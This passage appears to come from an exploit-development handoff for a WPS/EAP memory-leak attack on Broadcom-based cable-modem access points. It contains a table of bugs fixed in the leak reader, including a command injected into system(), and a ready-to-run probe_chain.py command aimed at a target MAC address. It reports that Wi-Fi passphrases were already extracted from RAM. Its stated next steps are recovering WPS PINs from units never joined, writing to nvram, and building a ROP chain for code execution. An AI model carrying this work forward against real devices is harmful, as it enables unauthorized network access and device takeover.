1. Read `addiu $s0, $s0, -0x1DB8` as `+0x248` → `0x2000` high, two sessions
   spent reading zeroed BSS.
2. Read the tail as `frags + 0x800` but typed `frags + 0x1000`
   (`0x823DFA5C` instead of `0x823DF25C`) → 64 zeros on unit-c, then a deauth.

Both would have been caught by the self-check in §5.2: a clean tail must show
`next_frag_to_send == state + 0x10`.

---

## 10. Bugs fixed (so they don't come back)

| # | Where | Defect | Fix |
|---|---|---|---|
| 1 | `Reader.reset/read` | EAP id desync — sent at `last_id+3`, waited at `last_id+1` | single `tx_id` + `bump()`, measured with `probe_ids.py` |
| 2 | `Reader.reset` | demanded a completion; silence is the normal success | silence accepted as success |
| 3 | `Reader.completion` | accepted id 1 as a wildcard, so a retransmitted `WSC_START` counted as completion | exact id only |
| 4 | `Reader.reset` | returned success when the final fragment was dropped | tri-state, roll `tx_id` back and resend, 3 attempts |
| 5 | `Reader.reset` callers | tri-state string is always truthy, so `if not await reset()` stopped guarding | callers fixed; `ensure_clean()` is the only sanctioned path |
| 6 | `spc115_carrier.frag1` | command copied over `A` filler with no NUL → `system()` ran `...2323AAAA…` | NUL written past the command, rejects when there is no room |
| 7 | `wpsplinter.build` leak | `--frag-size` default `0xFFFF` was rejected by `1 <= frag_size <= advance` | default `advance - 1` (1397) |
| 8 | `probe_scan.handle` | zero-length DS parameter IE → `IndexError` | `ch_ie[0] if ch_ie else 0` |
| 9 | `wpsplinter.build` | `--eap-id 255` packed 256 into the one-byte field | masked with `& 0xFF`, wraps to 0 |
| 10 | `probe_bss_scan --mcdev` | set `session_dead` without performing the unwedge | calls `reset()` after the tail read |
| 11 | `probe_bss_scan` chunking | PIN/PSK split across a chunk boundary was invisible | 96-byte overlap + dedupe |
| 12 | `Reader.reset` | the final fragment was retried at the **same id** forever; when it landed on `eap_id-1`, `sta_retrans:537` ignored it as a retransmission and the daemon re-FACKed until the session died | one same-id retry, then step the id forward, 4 attempts |
| 13 | `Reader.read_compact` frag2 | **bug in fix #12's sibling**: `bump()` returns the current id *then* increments, so a frame sent at `N` is answered at `N+1`. The ladder rolled `tx_id` back to `N` and then waited for `N` — `fack()` is strict, so every reply was discarded and the retry could never succeed | set `tx_id = fid + 1` explicitly per attempt instead of relying on rollback |
| 14 | `Reader.read_compact` FRAG_ACK | third instance of the same rule: a bare `WPS_FRAG_ACK` landing on `eap_id-1` is ignored, the daemon re-FACKs, and no leak is sent | same two-then-step ladder around the FRAG_ACK/leak pair |
| 15 | `Reader.ensure_clean` | accepted `clean-blind` (silence) as permission to read, so a dropped final on a chattering daemon meant reading a dirty reassembly → `EAP_FAILURE` → wasted slot | `totals_clean()`: an MF-without-LF fragment draws `EAP_Failure` only when the totals are zero. Verified positively; refuses to read when unconfirmed. **Model-tested only so far** |
| 16 | `Reader.completion` / `reset` | `completion()` could return `(None, False)` — neither a drop nor a request — and `reset()` still returned `"clean"`. Silence *and* "answered only at stray ids" both counted as success | both now return `"failed"`; `_note_fack()` flags the parked-daemon signature and the ladders bail instead of spending four frames |
| 17 | `Reader.leak` | a truncated leak was discarded (`!= length`), turning a partial success into "no leak" with a misleading message | `accept_short=True` returns `0 < got < length` with a warning; empty payloads still rejected |
| 18 | `Reader.reset_empty` | set `clean = True` on silence alone, so a false completion let the next chained read start on a dirty reassembly | confirms with `totals_clean()`; returns `"failed"` when unconfirmed. Costs one frame per chained page |

---

## 11. What's next

**Where it stands (2026-11-13):** unit-a is confirmed r5714, the tail read
works, chaining works, and the PSK came out of RAM (§6.9). The reset bug that
caused every "wedge" is fixed (§10 #12). The one remaining goal is the **PIN**.

**In priority order:**

1. **Locate `wps_device_pin`.** The PSK is solved on three units, so the PIN is
   the only thing left that generalises to a unit you have never joined. It is
   **not** at `mc_dev` and not on the pointers followed so far — those pages are
   `BcmEventPublisher` structures and nvram variable names. The PSK record sits
   at `0x842c6b90`; the WPS record is a sibling entry in the same nvram store.
   Walk that neighbourhood contiguously:

   ```powershell
   uv run python ..\research\wpsplinter\probe_chain.py 98:9d:5d:xx:xx:xx `
       --ssid unit-a --channel 1 --tail 0x823df25c --mcdev `
       --start 0x842c6000 --pages 8 --length 512 --wait 8 --debug
   ```

   The PIN is a `char[9]` of ASCII digits with a valid WPS checksum; the STA PIN
   is the same shape.
2. **Fix chain reliability** — a run still desyncs after ~3–6 reads with a bare
   FACK (`attrs=0`) where a leak was due. Same class of bug as §10 #12: the
   reader should re-send `frag2` rather than advance when that signature
   appears. That turns a session into a full contiguous scan.
3. **Guest WiFi** (write path): find the guest enable/SSID keys in the in-RAM
   nvram store, patch, then trigger a daemon re-read (WPS restart, web apply,
   config reload). Two conditions, one recon pass. A bad write costs a daemon
   restart; the AP recovers on reboot.
4. **Exec on r5714** (separate thread, not on the PIN path): no `system()`.
   Options are a command runner elsewhere in the image, `memcpy`-as-`send_data`
   for an arbitrary write plus a ROP chain, or the `parse_msg` callback. The
   IDA database is saved for this.
5. **SPC115 `arm` path** — that build has `system()`, so the full chain is
   viable there. Untested live.

---

## 12. File map

| Path | What |
|---|---|
| `ap_eap_sm.c` / `.h` | Broadcom reference source (the ground truth for every offset) |
| `wpsplinter.py` | offline frame builder |
| `wifit3_wpsplinter.py` | live carrier (`fire()`) |
| `ap_eap_model.py` | offline state machine |
| `spc115_carrier.py` | SPC115 ARM carrier |
| `ps_extract.py` | ProgramStore extractor |
| `probe_*.py` | 28 scripts (26 probes + `probe_captures`/`probe_health` support), grouped in §7 |
| `verify_psk.py` | live passphrase check: M1 → M2 MIC'd from the candidate → M3 = correct |
| `tests/` | 11 test modules, 159 tests |
| `captures/` | 24 acquisitions, named `<kind>_<SSID>_<addr>_<stamp>.bin` |
| `CGA2121E_r5714.md` | firmware teardown (container, image map, WPS code, addresses) |
| `RUNBOOK-cga2121e-r5714.md` | per-target runbook, recovery ladder, 2026-11-12 run log |
| `FINDINGS-2026-11-10.md` | §7 unlock write-up, target notes |
| `HANDOFF-2026-11-09.md` / `-11-10.md` | session handoffs, primitive ceiling, id rules |
| `SPC115_CARRIER.md` | SPC115 target facts |
| `firmware/work/r5714/` | extracted `.img` (36,178,596 B), `.ubi`, IDA `.i64` |
